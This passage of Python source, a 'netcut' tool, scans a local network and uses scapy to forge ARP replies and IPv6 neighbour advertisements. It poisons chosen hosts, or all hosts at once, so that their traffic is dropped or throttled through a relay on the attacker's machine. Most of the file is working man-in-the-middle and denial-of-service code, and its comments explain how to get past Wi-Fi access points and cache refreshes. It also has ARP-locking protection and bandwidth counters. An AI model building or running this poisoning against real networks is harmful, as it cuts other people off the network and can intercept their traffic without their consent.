        def reverse(ip: str) -> tuple[str, str]:
            try:
                return ip, socket.gethostbyaddr(ip)[0]
            except Exception:
                return ip, ""

        try:
            with concurrent.futures.ThreadPoolExecutor(max_workers=32) as pool:
                futures = [pool.submit(reverse, ip) for ip in ips]
                for future in concurrent.futures.as_completed(futures, timeout=5):
                    try:
                        ip, name = future.result(timeout=1)
                    except Exception:
                        continue
                    if name:
                        with self._lock:
                            if ip in self.hosts:
                                self.hosts[ip].hostname = name
        except concurrent.futures.TimeoutError:
            pass

    # -- poisoning -----------------------------------------------------------
    def gateway_link_local(self) -> str:
        # Prefer the router's real link-local once it has been observed; the
        # IPv6 default route points at it, so it must be correct for a cut to
        # bite. Fall back to the EUI-64 form until an advertisement is seen.
        return self._gateway_ll or _eui64_link_local(self.cfg.gateway_mac)

    def _victim_link_local(self, host: Host) -> str:
        mac = host.mac.lower()
        with self._v6_lock:
            learned = self._ll_by_mac.get(mac)
        return learned or _eui64_link_local(mac)

    def _own_link_local(self) -> str:
        """This machine's real IPv6 link-local, used as the source of our
        discovery probes so neighbours actually answer them."""
        try:
            from scapy.all import in6_getifaddr

            for addr, _scope, ifn in in6_getifaddr():
                if ifn == self.cfg.iface and addr.lower().startswith("fe80"):
                    return addr
        except Exception:
            pass
        return _eui64_link_local(self.cfg.mac)

    def _probe_v6(self, settle: float = 2.5) -> None:
        """Actively map the IPv6 neighbourhood.

        A quiet device never reveals its IPv6 addresses passively, so a cut
        that waits for traffic would only ever drop its IPv4. Pinging the
        all-nodes multicast makes every on-link host answer from its real
        link-local, and a router solicitation pulls a fresh advertisement that
        carries the router's link-local. The passive learner records both, so
        this only has to send and wait briefly.
        """
        self._start_v6_learner()
        own_ll = self._own_link_local()
        if not own_ll:
            return
        try:
            frames = [
                Ether(dst="33:33:00:00:00:01", src=self.cfg.mac)
                / IPv6(src=own_ll, dst="ff02::1", hlim=255)
                / ICMPv6EchoRequest(),
                Ether(dst="33:33:00:00:00:02", src=self.cfg.mac)
                / IPv6(src=own_ll, dst="ff02::2", hlim=255)
                / ICMPv6ND_RS()
                / ICMPv6NDOptSrcLLAddr(lladdr=self.cfg.mac),
            ]
            self._send(frames)
            self._stop.wait(settle)
        except Exception as exc:
            sys.stderr.write(f"IPv6 discovery unavailable: {exc}\n")

    def _probe_v6_async(self) -> None:
        """Run one discovery sweep in the background, never more than one at a
        time, so repeated scans or a cut-all do not stack probes."""
        if self._v6_probing or self._stop.is_set():
            return
        self._v6_probing = True

        def job() -> None:
            try:
                self._probe_v6()
            finally:
                self._v6_probing = False

        threading.Thread(target=job, daemon=True).start()

    def _host_macs(self) -> set[str]:
        with self._lock:
            return {
                h.mac.lower()
                for h in self.hosts.values()
                if not h.protected and h.mac
            }

    def _start_v6_learner(self) -> None:
        """Passively map IPv6 addresses to MACs so NDP can be poisoned."""
        if self._v6_sniffer is not None:
            return
        for expr in ("ip6", None):
            try:
                self._v6_sniffer = AsyncSniffer(
                    iface=self.cfg.iface,
                    filter=expr,
                    prn=self._learn_v6,
                    store=False,
                )
                self._v6_sniffer.start()
                return
            except Exception:
                self._v6_sniffer = None
                if expr is None:
                    sys.stderr.write("IPv6 learner unavailable\n")

    def _stop_v6_learner(self) -> None:
        if self._v6_sniffer is not None:
            try:
                self._v6_sniffer.stop()
            except Exception:
                pass
            self._v6_sniffer = None

    def _remember_v6(self, mac: str, addr: str) -> None:
        if not mac or not addr:
            return
        low = addr.lower()
        if low.startswith("fe80"):
            # a real link-local: keep it so NDP can be poisoned against a
            # device whose interface id is randomized (EUI-64 would be wrong)
            with self._v6_lock:
                self._ll_by_mac[mac] = low
                self._mac_by_v6[low] = mac
            return
        if low.startswith(("ff", "::")):
            return  # multicast / unspecified: not a poisoning target
        with self._v6_lock:
            self._v6_by_mac.setdefault(mac, set()).add(low)
            self._mac_by_v6[low] = mac

    def _learn_v6(self, packet) -> None:
        if Ether not in packet or IPv6 not in packet:
            return
        src_mac = packet[Ether].src.lower()
        dst_mac = packet[Ether].dst.lower()
        src6 = str(packet[IPv6].src).lower()
        # The router advertises (and routes) from its link-local. Capture it
        # straight from the gateway's traffic so gateway_link_local() is exact.
        if (
            self.cfg.gateway_mac
            and src_mac == self.cfg.gateway_mac.lower()
            and src6.startswith("fe80")
        ):
            self._gateway_ll = src6
        known = self._host_macs()
        if src_mac in known:
            self._remember_v6(src_mac, packet[IPv6].src)
        if dst_mac in known:
            self._remember_v6(dst_mac, packet[IPv6].dst)

    def _v6_poison_frames(self, host: Host) -> list:
        cfg = self.cfg
        gw_ll = self.gateway_link_local()
        if not gw_ll or not cfg.gateway_mac:
            return []
        host_mac = host.mac.lower()
        with self._v6_lock:
            addrs = sorted(self._v6_by_mac.get(host_mac, set()))
        victim_ll = self._victim_link_local(host)
        if not victim_ll:
            return []
        namac = cfg.mac.lower()
        gwmac = cfg.gateway_mac.lower()
        frames: list = []
        # Victim side: rewrite its neighbour entry for the router's link-local
        # to our MAC. The IPv6 default route resolves off-link traffic through
        # that link-local, so this alone steers everything the device sends to
        # the internet onto us (where a hard cut drops it) -- no knowledge of
        # the victim's own global addresses required, which is why a quiet
        # device is now cut instead of staying on IPv6. R=1 marks us a router
        # so stacks accept the override of a router entry.
        for dst6 in [victim_ll, *addrs]:
            if not dst6:
                continue
            frames.append(
                Ether(dst=host_mac, src=cfg.mac)
                / IPv6(src=gw_ll, dst=dst6, hlim=255)
                / ICMPv6ND_NA(tgt=gw_ll, R=1, S=0, O=1)
                / ICMPv6NDOptDstLLAddr(lladdr=namac)
            )
        # Gateway side: for every global address we have learned, tell the
        # router it now lives at our MAC so the inbound direction is captured
        # too. Without a learned address this half is skipped, but the upstream
        # cut above is already enough to sever the host.
        for addr in addrs:
            frames.append(
                Ether(dst=gwmac, src=cfg.mac)
                / IPv6(src=addr, dst=gw_ll, hlim=255)
                / ICMPv6ND_NA(tgt=addr, R=0, S=0, O=1)
                / ICMPv6NDOptDstLLAddr(lladdr=namac)
            )
        return frames

    def _v6_restore_frames(self, host: Host) -> list:
        cfg = self.cfg
        gw_ll = self.gateway_link_local()
        if not gw_ll or not cfg.gateway_mac:
            return []
        host_mac = host.mac.lower()
        with self._v6_lock:
            addrs = sorted(self._v6_by_mac.get(host_mac, set()))
        victim_ll = self._victim_link_local(host)
        if not victim_ll:
            return []
        gwmac = cfg.gateway_mac.lower()
        frames: list = []
        # Put the router's real MAC back in the victim's neighbour cache.
        for dst6 in [victim_ll, *addrs]:
            if not dst6:
                continue
            frames.append(
                Ether(dst=host_mac, src=cfg.mac)
                / IPv6(src=gw_ll, dst=dst6, hlim=255)
                / ICMPv6ND_NA(tgt=gw_ll, R=1, S=0, O=1)
                / ICMPv6NDOptDstLLAddr(lladdr=gwmac)
            )
        for addr in addrs:
            frames.append(
                Ether(dst=gwmac, src=cfg.mac)
                / IPv6(src=addr, dst=gw_ll, hlim=255)
                / ICMPv6ND_NA(tgt=addr, R=0, S=0, O=1)
                / ICMPv6NDOptDstLLAddr(lladdr=host_mac)
            )
        return frames

    def _poison_frames(self, host: Host) -> list:
        cfg = self.cfg
        frames = [
            Ether(dst=host.mac, src=cfg.mac)
            / ARP(
                op=2,
                psrc=cfg.gateway_ip,
                pdst=host.ip,
                hwsrc=cfg.mac,
                hwdst=host.mac,
            )
        ]
        if cfg.gateway_mac:
            frames.extend(
                [
                    Ether(dst=cfg.gateway_mac, src=cfg.mac)
                    / ARP(
                        op=2,
                        psrc=host.ip,
                        pdst=cfg.gateway_ip,
                        hwsrc=cfg.mac,
                        hwdst=cfg.gateway_mac,
                    ),
                    # Many gateways ignore unsolicited replies but still
                    # learn the sender of an ARP request. This makes the
                    # download direction come through us too, which is what
                    # turns a soft cut (uploads only) into a real one.
                    Ether(dst=cfg.gateway_mac, src=cfg.mac)
                    / ARP(
                        op=1,
                        psrc=host.ip,
                        pdst=cfg.gateway_ip,
                        hwsrc=cfg.mac,
                        hwdst=cfg.gateway_mac,
                    ),
                ]
            )
        frames.extend(self._v6_poison_frames(host))
        return frames

    def _restore_frames(self, host: Host) -> list:
        cfg = self.cfg
        host_mac = host.mac.lower()
        return [
            # Victim's view of the gateway. The Ethernet source is our real
            # MAC so access points that reject spoofed sources still forward
            # it; the ARP payload carries the correct gateway MAC.
            Ether(dst=host.mac, src=cfg.mac)
            / ARP(
                op=2,
                psrc=cfg.gateway_ip,
                pdst=host.ip,
                hwsrc=cfg.gateway_mac,
                hwdst=host.mac,
            ),
            Ether(dst=host.mac, src=cfg.mac)
            / ARP(
                op=1,
                psrc=cfg.gateway_ip,
                pdst=host.ip,
                hwsrc=cfg.gateway_mac,
                hwdst=host.mac,
            ),
            # Original spoofed-source variants for wired LANs and permissive
            # access points.
            Ether(dst=host.mac, src=cfg.gateway_mac)
            / ARP(
                op=2,
                psrc=cfg.gateway_ip,
                pdst=host.ip,
                hwsrc=cfg.gateway_mac,
                hwdst=host.mac,
            ),
            Ether(dst=BCAST, src=cfg.gateway_mac)
            / ARP(
                op=2,
                psrc=cfg.gateway_ip,
                pdst=cfg.gateway_ip,
                hwsrc=cfg.gateway_mac,
                hwdst=BCAST,
            ),
            # Gateway's view of the victim. Again the Ethernet source is ours
            # (accepted by the AP) while the ARP payload holds the real MAC.
            # This is what makes the download direction recover on Wi-Fi.
            Ether(dst=cfg.gateway_mac, src=cfg.mac)
            / ARP(
                op=2,
                psrc=host.ip,
                pdst=cfg.gateway_ip,
                hwsrc=host_mac,
                hwdst=cfg.gateway_mac,
            ),
            Ether(dst=cfg.gateway_mac, src=cfg.mac)
            / ARP(
                op=1,
                psrc=host.ip,
                pdst=cfg.gateway_ip,
                hwsrc=host_mac,
                hwdst=cfg.gateway_mac,
            ),
            # True-source variant for wired LANs.
            Ether(dst=cfg.gateway_mac, src=host_mac)
            / ARP(
                op=2,
                psrc=host.ip,
                pdst=cfg.gateway_ip,
                hwsrc=host_mac,
                hwdst=cfg.gateway_mac,
            ),
        ] + self._v6_restore_frames(host)

    def _protect_frames(self) -> list:
        cfg = self.cfg
        frames = [
            Ether(dst=BCAST, src=cfg.mac)
            / ARP(
                op=2,
                psrc=cfg.ip,
                pdst="255.255.255.255",
                hwsrc=cfg.mac,
                hwdst=BCAST,
            )
        ]
        if cfg.gateway_mac:
            frames.append(
                Ether(dst=cfg.gateway_mac, src=cfg.mac)
                / ARP(
                    op=2,
                    psrc=cfg.ip,
                    pdst=cfg.gateway_ip,
                    hwsrc=cfg.mac,
                    hwdst=cfg.gateway_mac,
                )
            )
            frames.append(
                Ether(dst=cfg.mac, src=cfg.gateway_mac)
                / ARP(
                    op=2,
                    psrc=cfg.gateway_ip,
                    pdst=cfg.ip,
                    hwsrc=cfg.gateway_mac,
                    hwdst=cfg.mac,
                )
            )
        return frames

    def _send(self, frames: list) -> None:
        if not frames:
            return
        try:
            sendp(frames, iface=self.cfg.iface, verbose=0)
        except Exception as exc:
            sys.stderr.write(f"send error: {exc}\n")

    def _run(self) -> None:
        while not self._stop.is_set():
            frames: list = []
            with self._lock:
                active = list(self.active) if not self.paused else []
                paused_active = list(self.active) if self.paused else []
            if paused_active:
                # Keep forwarding whatever still arrives during a pause.
                until = time.monotonic() + max(10.0, self.interval * 4)
                for ip in paused_active:
                    self._grace[ip] = until
                self._start_relay()
            for ip in active:
                host = self.hosts.get(ip)
                if host and host.poisoned:
                    # two rounds per tick: Wi-Fi clients and gateways refresh
                    # their ARP entries aggressively, a single unicast reply
                    # can be overwritten before the next tick
                    batch = self._poison_frames(host)
                    frames.extend(batch)
                    frames.extend(batch)
            if self.protect_on:
                frames.extend(self._protect_frames())
            self._send(frames)
            self._stop.wait(self.interval)

    def poison(self, ip: str) -> str:
        host = self.hosts.get(ip)
        if not host:
            return f"unknown host {ip}"
        if host.protected:
            return f"refusing to cut protected host {ip} (self/gateway)"
        if host.whitelisted:
            return f"refusing to cut whitelisted host {ip}"
        host.poisoned = True
        with self._lock:
            self.active.add(ip)
        # Learn this host's real IPv6 identity (link-local, globals) so the
        # worker's next tick can steer its IPv6 onto us as well, not just v4.
        self._probe_v6_async()
        self._send(self._poison_frames(host) * 3)
        return f"cut {ip} ({host.mac})"

    def poison_many(self, ips: list[str]) -> list[str]:
        return [self.poison(ip) for ip in ips]

    def release(self, ip: str) -> str:
        host = self.hosts.get(ip)
        if not host:
            return f"unknown host {ip}"
        if not host.poisoned:
            return f"{ip} is not cut"
        with self._lock:
            self.active.discard(ip)
        host.poisoned = False
        with self._rate_lock:
            self._buckets.pop((ip, "in"), None)
            self._buckets.pop((ip, "out"), None)
        frames: list = []
        for _ in range(4):
            frames.extend(self._restore_frames(host))
        self._send(frames)
        # Keep the victim working while its own ARP entry ages out. This is
        # what makes resume instant even when the AP blocks spoofed frames.
        self._grace[ip] = time.monotonic() + self._grace_seconds
        self._start_relay()
        return f"resumed {ip}"

    def release_all(self) -> list[str]:
        with self._lock:
            ips = [ip for ip, h in self.hosts.items() if h.poisoned]
        return [self.release(ip) for ip in ips]

    def cut_all(self) -> list[str]:
        with self._lock:
            ips = [ip for ip, h in self.hosts.items() if not h.protected]
        return [self.poison(ip) for ip in ips]

    # -- extras --------------------------------------------------------------
    def wake(self, ip: str) -> str:
        host = self.hosts.get(ip)
        if not host:
            return f"unknown host {ip}"
        try:
            mac = bytes.fromhex(host.mac.replace(":", "").replace("-", ""))
        except ValueError:
            return f"invalid MAC for {ip}"
        if len(mac) != 6:
            return f"invalid MAC for {ip}"
        payload = b"\xff" * 6 + mac * 16
        frame = Ether(dst=BCAST, src=self.cfg.mac) / Raw(load=payload)
        self._send([frame] * 3)
        return f"wake-on-LAN sent to {ip} ({host.mac})"

    def ping(self, ip: str, timeout: float = 0.9) -> float | None:
        if platform.system() == "Windows":
            command = ["ping", "-n", "1", "-w", str(int(timeout * 1000)), ip]
        else:
            command = ["ping", "-c", "1", "-W", str(max(1, int(round(timeout)))), ip]
        try:
            completed = subprocess.run(
                command, capture_output=True, text=True, timeout=timeout + 1.5
            )
        except Exception:
            return None
        output = (completed.stdout or "") + (completed.stderr or "")
        match = re.search(r"time[=<]\s*(\d+(?:[.,]\d+)?)\s*ms", output, re.IGNORECASE)
        if match:
            return float(match.group(1).replace(",", "."))
        if completed.returncode == 0:
            return 0.5
        return None

    def cut_for(self, ip: str, seconds: float) -> str:
        message = self.poison(ip)
        if not self.hosts.get(ip) or not self.hosts[ip].poisoned:
            return message
        seconds = max(1.0, float(seconds))

        def release_later() -> None:
            self._stop.wait(seconds)
            if not self._stop.is_set() and self.hosts.get(ip) and self.hosts[ip].poisoned:
                self.release(ip)

        timer = threading.Thread(target=release_later, daemon=True)
        with self._lock:
            self._timers.append(timer)
        timer.start()
        return f"{message} for {seconds:g}s"

    # -- protection ----------------------------------------------------------
    def start_protect(self) -> None:
        if self.protect_on:
            return
        self.protect_on = True
        self._lock_arp(self.cfg.gateway_ip, self.cfg.gateway_mac)
        self._lock_arp(self.cfg.ip, self.cfg.mac)
        self._send(self._protect_frames())
        try:
            self._protect_sniffer = AsyncSniffer(
                iface=self.cfg.iface, filter="arp", prn=self._on_arp, store=False
            )
            self._protect_sniffer.start()
        except Exception as exc:
            sys.stderr.write(f"protect sniffer unavailable: {exc}\n")

    def stop_protect(self) -> None:
        if not self.protect_on:
            return
        self.protect_on = False
        if self._protect_sniffer is not None:
            try:
                self._protect_sniffer.stop()
            except Exception:
                pass
            self._protect_sniffer = None
        self._unlock_arp(self.cfg.gateway_ip)
        self._unlock_arp(self.cfg.ip)

    def _on_arp(self, packet) -> None:
        if not self.protect_on or ARP not in packet:
            return
        if packet[ARP].op != 2:
            return
        claimed_ip = packet[ARP].psrc
        claimed_mac = packet[ARP].hwsrc.lower()
        if claimed_ip == self.cfg.ip and claimed_mac != self.cfg.mac.lower():
            self._send(self._protect_frames())
        elif (
            claimed_ip == self.cfg.gateway_ip
            and self.cfg.gateway_mac
            and claimed_mac != self.cfg.gateway_mac.lower()
        ):
            self._send(self._protect_frames())

    def _lock_arp(self, ip: str, mac: str) -> None:
        if not mac:
            return
        try:
            if platform.system() == "Windows":
                subprocess.run(["arp", "-s", ip, mac], capture_output=True, check=False)
            else:
                subprocess.run(
                    ["ip", "neigh", "replace", ip, "lladdr", mac, "nud", "permanent"],
                    capture_output=True,
                    check=False,
                )
        except Exception:
            pass

    def _unlock_arp(self, ip: str) -> None:
        try:
            if platform.system() == "Windows":
                subprocess.run(["arp", "-d", ip], capture_output=True, check=False)
            else:
                subprocess.run(
                    ["ip", "neigh", "del", ip], capture_output=True, check=False
                )
        except Exception:
            pass

    # -- bandwidth -----------------------------------------------------------
    def start_stats(self) -> None:
        if self._stats_sniffer is not None:
            return
        for expr in ("ip or ip6 or vlan", "ip or ip6", None):
            try:
                self._stats_sniffer = AsyncSniffer(
                    iface=self.cfg.iface,
                    filter=expr,
                    prn=self._count,
                    store=False,
                )
                self._stats_sniffer.start()
                return
            except Exception as exc:
                self._stats_sniffer = None
                if expr is None:
                    sys.stderr.write(f"stats sniffer unavailable: {exc}\n")

    def stop_stats(self) -> None:
        if self._stats_sniffer is not None:
            try:
                self._stats_sniffer.stop()
            except Exception:
                pass
            self._stats_sniffer = None

    def _count(self, packet) -> None:
        size = len(packet)
        with self._lock:
            if IP in packet:
                src = packet[IP].src
                dst = packet[IP].dst
                host = self.hosts.get(src)
                if host:
                    host.tx += size
                host = self.hosts.get(dst)
                if host:
                    host.rx += size
                return
            if IPv6 in packet:
                # Credit both directions to match the IPv4 branch, otherwise
                # IPv6 downloads never show up in the per-host rate.
                src_host = self.hosts.get(self._mac_by_v6.get(packet[IPv6].src, ""))
                if not src_host and Ether in packet:
                    smac = packet[Ether].src.lower()
                    src_host = next((h for h in self.hosts.values() if h.mac.lower() == smac), None)
                if src_host:
                    src_host.tx += size
                dst_host = self.hosts.get(self._mac_by_v6.get(packet[IPv6].dst, ""))
                if not dst_host and Ether in packet:
                    dmac = packet[Ether].dst.lower()
                    dst_host = next((h for h in self.hosts.values() if h.mac.lower() == dmac), None)
                if dst_host:
                    dst_host.rx += size

    def reset_stats(self) -> None:
        with self._lock:
            for host in self.hosts.values():
                host.rx = host.tx = 0
                host.rate_in = host.rate_out = 0.0

    # -- speed limiting (userspace L2 relay) ---------------------------------
    def snapshot(self) -> list[dict]:
        with self._lock:
            ordered = sorted(self.hosts.values(), key=lambda h: ipaddress.ip_address(h.ip))
            return [
                {
                    "ip": h.ip,
                    "mac": h.mac,
                    "vendor": h.vendor,
                    "hostname": h.hostname,
                    "alias": h.alias,
                    "device_type": h.device_type,
                    "protected": h.protected,
                    "whitelisted": h.whitelisted,
                    "priority": h.priority,
                    "poisoned": h.poisoned,
                    "heartbeat": h.last_seen,
                    "limit": h.limit_kbps,
                    "latency": h.latency_ms,
                    "rx": h.rx,
                    "tx": h.tx,
                    "ipv6": sorted(self._v6_by_mac.get(h.mac.lower(), set())),
                }
                for h in ordered
            ]

    def set_limit(self, ip: str, kbps: float) -> str:
        host = self.hosts.get(ip)
        if not host:
            return f"unknown host {ip}"
        if host.protected:
            return f"refusing to control protected host {ip}"
        host.limit_kbps = max(0.0, float(kbps))
        if host.limit_kbps > 0:
            self._start_relay()
            if not host.poisoned:
                self.poison(ip)
            return f"{ip} limited to {host.limit_kbps:g} kbps"
        # zero limit while poisoned means a hard cut
        if host.poisoned:
            return f"{ip} limit cleared; still cut"
        return f"{ip} limit cleared"

    def set_paused(self, paused: bool) -> str:
        if paused and not self.paused:
            self.paused = True
            # hand the network back while paused, keep the selection
            with self._lock:
                hosts = [self.hosts[ip] for ip in list(self.active) if ip in self.hosts]
            frames: list = []
            until = time.monotonic() + self._grace_seconds
            for host in hosts:
                for _ in range(3):
                    frames.extend(self._restore_frames(host))
                self._grace[host.ip] = until
            self._send(frames)
            self._start_relay()
            return "paused (traffic restored, targets remembered)"
        if not paused and self.paused:
            self.paused = False
            with self._lock:
                for ip in self.active:
                    self._grace.pop(ip, None)
            return "resumed control"
        return "already paused" if paused else "not paused"

    def _start_relay(self) -> None:
        if self._relay_sniffer is not None:
            return
        # Many APs bridge client traffic inside 802.1Q tags. A plain "ip"
        # filter misses those frames entirely, which silently turns a
        # throttle into a hard cut. Match tagged and IPv6 traffic too, and
        # fall back to an unfiltered sniffer if libpcap lacks a feature.
        for expr in ("ip or ip6 or vlan", "ip or ip6", None):
            try:
                self._relay_sniffer = AsyncSniffer(
                    iface=self.cfg.iface,
                    filter=expr,
                    prn=self._relay_packet,
                    store=False,
                )
                self._relay_sniffer.start()
                return
            except Exception as exc:
                self._relay_sniffer = None
                if expr is None:
                    sys.stderr.write(f"relay sniffer unavailable: {exc}\n")

    def _stop_relay(self) -> None:
        if self._relay_sniffer is not None:
            try:
                self._relay_sniffer.stop()
            except Exception:
                pass
            self._relay_sniffer = None

    def _allow(self, ip: str, direction: str, nbytes: int) -> bool:
        host = self.hosts.get(ip)
        if not host or host.limit_kbps <= 0:
            return False
        rate = host.limit_kbps * 1000.0 / 8.0
        if rate <= 0:
            return False
        key = (ip, direction)
        now = time.monotonic()
        with self._rate_lock:
            tokens, last = self._buckets.get(key, [rate, now])
            tokens = min(rate, tokens + (now - last) * rate)
            if tokens >= nbytes:
                tokens -= nbytes
                allowed = True
            else:
                allowed = False
            self._buckets[key] = [tokens, now]
        return allowed

    def _host_by_mac(self, mac: str) -> Host | None:
        low = mac.lower()
        with self._lock:
            for host in self.hosts.values():
                if host.mac.lower() == low:
                    return host
        return None

    def _relay_packet(self, packet) -> None:
        cfg = self.cfg
        if Ether not in packet:
            return
        dst_mac = packet[Ether].dst.lower()
        src_mac = packet[Ether].src.lower()
        # only forward frames the poison actually steered to us
        if dst_mac != cfg.mac.lower() or src_mac == cfg.mac.lower():
            return
        host: Host | None = None
        direction = ""
        layer = None
        if IP in packet:
            layer = packet[IP]
            # Resolve with .get, never "x in dict" then dict[x]: a concurrent
            # scan() can delete the host between the test and the lookup and
            # raise KeyError inside the sniffer callback.
            host = self.hosts.get(layer.src)
            if host is not None:
                direction = "out"
            else:
                host = self.hosts.get(layer.dst)
                direction = "in" if host is not None else ""
        elif IPv6 in packet:
            layer = packet[IPv6]
            with self._v6_lock:
                src_ip = self._mac_by_v6.get(layer.src)
                dst_ip = self._mac_by_v6.get(layer.dst)
            host = self.hosts.get(src_ip) if src_ip else None
            if host is not None:
                direction = "out"
            elif dst_ip and self.hosts.get(dst_ip) is not None:
                host, direction = self.hosts.get(dst_ip), "in"
            else:
                # address not learned yet: fall back to the Ethernet MAC
                host = self._host_by_mac(src_mac)
                if host is not None:
                    direction = "out"
                else:
                    host = self._host_by_mac(dst_mac)
                    direction = "in" if host is not None else ""
        if host is None or not direction:
            return

        now = time.monotonic()

        grace = self._grace.get(host.ip, 0.0)
        if host.poisoned:
            if host.limit_kbps <= 0:
                return  # hard cut
            if not self._allow(host.ip, direction, len(packet)):
                return
        elif now >= grace:
            return  # no longer ours to forward
        else:
            # Still using us after a release: the host's ARP cache has not
            # refreshed yet. Keep forwarding and extend the window so a phone
            # or console with a long cache timeout never drops offline.
            self._grace[host.ip] = now + self._grace_seconds

        if direction == "out":
            if not cfg.gateway_mac:
                return
            self._send([Ether(dst=cfg.gateway_mac, src=cfg.mac) / layer])
        else:
            self._send([Ether(dst=host.mac, src=cfg.mac) / layer])

    # -- rendering -----------------------------------------------------------
    def table(self, show_rates: bool = False) -> str:
        cfg = self.cfg
        lines: list[str] = []
        lines.append(
            f"{BOLD}netcut{RESET}  {cfg.iface}  {cfg.ip}/{cfg.netmask}  "
            f"mac {cfg.mac}  gw {cfg.gateway_ip} {cfg.gateway_mac}"
        )
        lines.append(
            f"{DIM}{'#':>3}  {'IP':<15} {'MAC':<17} {'VENDOR':<14} "
            f"{'HOSTNAME':<24} {'STATE':<5}"
            + (f" {'IN':>9} {'OUT':>9}" if show_rates else "")
            + RESET
        )
        with self._lock:
            ordered = sorted(self.hosts.values(), key=lambda h: ipaddress.ip_address(h.ip))
            snapshot = [
                (h.ip, h.mac, h.vendor, h.hostname, h.protected, h.poisoned,
                 h.rate_in, h.rate_out)
                for h in ordered
            ]
        for idx, (ip, mac, vendor, hostname, protected, poisoned,
                  rate_in, rate_out) in enumerate(snapshot):
            if protected and ip == cfg.gateway_ip:
                state = f"{CYN}GW{RESET}"
            elif protected:
                state = f"{CYN}self{RESET}"
            elif poisoned:
                state = f"{RED}CUT{RESET}"
            else:
                state = f"{GRN}on{RESET}"
            row = (
                f"{idx:>3}  {ip:<15} {mac:<17} {vendor[:14]:<14} "
                f"{(hostname or '-')[:24]:<24} {state:<5}"
            )
            if show_rates:
                row += f" {_human(rate_in):>9} {_human(rate_out):>9}"
            lines.append(row)
        return "\n".join(lines)

    def watch(self, interval: float = 1.5) -> None:
        self.start_stats()
        prev_totals: dict[str, tuple[float, int, int]] = {}
        try:
            while True:
                now = time.monotonic()
                with self._lock:
                    for host in self.hosts.values():
                        old = prev_totals.get(host.ip)
                        if old:
                            dt = now - old[0]
                            if dt > 0:
                                host.rate_in = (host.rx - old[1]) / dt
                                host.rate_out = (host.tx - old[2]) / dt
                        prev_totals[host.ip] = (now, host.rx, host.tx)
                _clear()
                print(self.table(show_rates=True))
                print(f"\n{DIM}ctrl+c to stop watching{RESET}")
                time.sleep(interval)
        except KeyboardInterrupt:
            pass

    def export(self, path: str) -> str:
        with self._lock:
            data = [
                {
                    "ip": h.ip,
                    "mac": h.mac,
                    "vendor": h.vendor,
                    "hostname": h.hostname,
                    "protected": h.protected,
                    "cut": h.poisoned,
                    "rx_bytes": h.rx,
                    "tx_bytes": h.tx,
                }
                for h in sorted(self.hosts.values(), key=lambda x: ipaddress.ip_address(x.ip))
            ]
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(data, fh, indent=2)
        return f"wrote {len(data)} hosts to {path}"

    # -- lifecycle -----------------------------------------------------------
    def resolve_targets(self, spec: str) -> list[str]:
        spec = spec.strip()
        if spec.lower() in ("all", "*"):
            with self._lock:
                return [ip for ip, h in self.hosts.items() if not h.protected]
        if spec in self.hosts:
            return [spec]
        if spec.isdigit():
            ordered = sorted(self.hosts, key=lambda x: ipaddress.ip_address(x))
            index = int(spec)
            if 0 <= index < len(ordered):
                return [ordered[index]]
        return []

    def shutdown(self) -> None:
        if self._shutdown_done:
            return
        self._shutdown_done = True
        self._stop.set()
        self._worker.join(timeout=2)
        with self._lock:
            poisoned = [self.hosts[ip] for ip in list(self.active) if ip in self.hosts]
            self.active.clear()
        frames: list = []
        for host in poisoned:
            host.poisoned = False
            for _ in range(3):
                frames.extend(self._restore_frames(host))
        self._send(frames)
        self.stop_protect()
        self.stop_stats()
        self._stop_relay()
        self._stop_v6_learner()


def _human(value: float) -> str:
    if value < 1024:
        return f"{value:.0f}B/s"
    for unit in ("K", "M", "G"):
        value /= 1024.0
        if value < 1024:
            return f"{value:.1f}{unit}B/s"
    return f"{value:.1f}TB/s"


def _clear() -> None:
    os.system("cls" if os.name == "nt" else "clear")


def _header() -> None:
    print(
        f"{BOLD}netcut.py{RESET} {DIM}free LAN control{RESET}  "
        f"{DIM}type 'help' for commands{RESET}\n"
    )


HELP = """\
commands:
  scan, s                 rescan the LAN
  list, ls                show the host table
  cut <ip|index|all>      poison a host so its traffic drops
  resume <ip|index|all>   restore a host's connectivity
  priority <ip> [on|off]  favour a host by capping everyone else
  protect [on|off]        lock your ARP entries / watch for spoofing
  stats [on|off]          start or stop per-host byte counters
  watch                   live bandwidth table (ctrl+c to return)
  export <file.json>      dump the host table
  info                    interface and gateway details
  reset                   zero the byte counters
  help                    this list
  quit, exit, q           restore everything and leave
"""


def run_shell(engine: Engine) -> None:
    _header()
    engine.scan()
    print(engine.table())
    print()
    while True:
        try:
            raw = input(f"{CYN}netcut>{RESET} ")
        except (EOFError, KeyboardInterrupt):
            print()
            return
        line = raw.strip()
        if not line:
            continue
        try:
            parts = shlex.split(line)
        except ValueError:
            print("unmatched quote")
            continue
        cmd, args = parts[0].lower(), parts[1:]

        if cmd in ("quit", "exit", "q"):
            return
        elif cmd == "help":
            print(HELP)
        elif cmd in ("scan", "s"):
            print("scanning...")
            engine.scan()
            print(engine.table())
        elif cmd in ("list", "ls"):
            print(engine.table())
        elif cmd == "info":
            cfg = engine.cfg
            print(
                f"interface : {cfg.iface}\n"
                f"address   : {cfg.ip}/{cfg.netmask}  ({cfg.cidr})\n"
                f"mac       : {cfg.mac}\n"
                f"gateway   : {cfg.gateway_ip}  {cfg.gateway_mac}\n"
                f"interval  : {engine.interval}s"
            )
        elif cmd == "cut":
            if not args:
                print("usage: cut <ip|index|all>")
                continue
            targets = engine.resolve_targets(args[0])
            if not targets:
                print(f"no host matches {args[0]}")
                continue
            for message in engine.poison_many(targets):
                print(message)
        elif cmd in ("resume", "uncut", "release"):
            if not args:
                print("usage: resume <ip|index|all>")
                continue
            targets = engine.resolve_targets(args[0])
            if not targets:
                print(f"no host matches {args[0]}")
                continue
            if args[0].lower() in ("all", "*"):
                messages = engine.release_all()
            else:
                messages = [engine.release(ip) for ip in targets]
            for message in messages or ["nothing to resume"]:
                print(message)
        elif cmd == "protect":
            state = args[0].lower() if args else "toggle"
            want = not engine.protect_on if state == "toggle" else state == "on"
            if want and not engine.protect_on:
                engine.start_protect()
                print("protection on (static ARP + spoof watch)")
            elif not want and engine.protect_on:
                engine.stop_protect()
                print("protection off")
            else:
                print(f"protection already {'on' if engine.protect_on else 'off'}")
        elif cmd == "stats":
            state = args[0].lower() if args else "toggle"
            if state == "on":
                engine.start_stats()
                print("byte counters on")
            elif state == "off":
                engine.stop_stats()
                print("byte counters off")
            else:
                print("usage: stats on|off")
        elif cmd == "watch":
            try:
                engine.watch()
            finally:
                print(engine.table())
        elif cmd == "export":
            if not args:
                print("usage: export <file.json>")
                continue
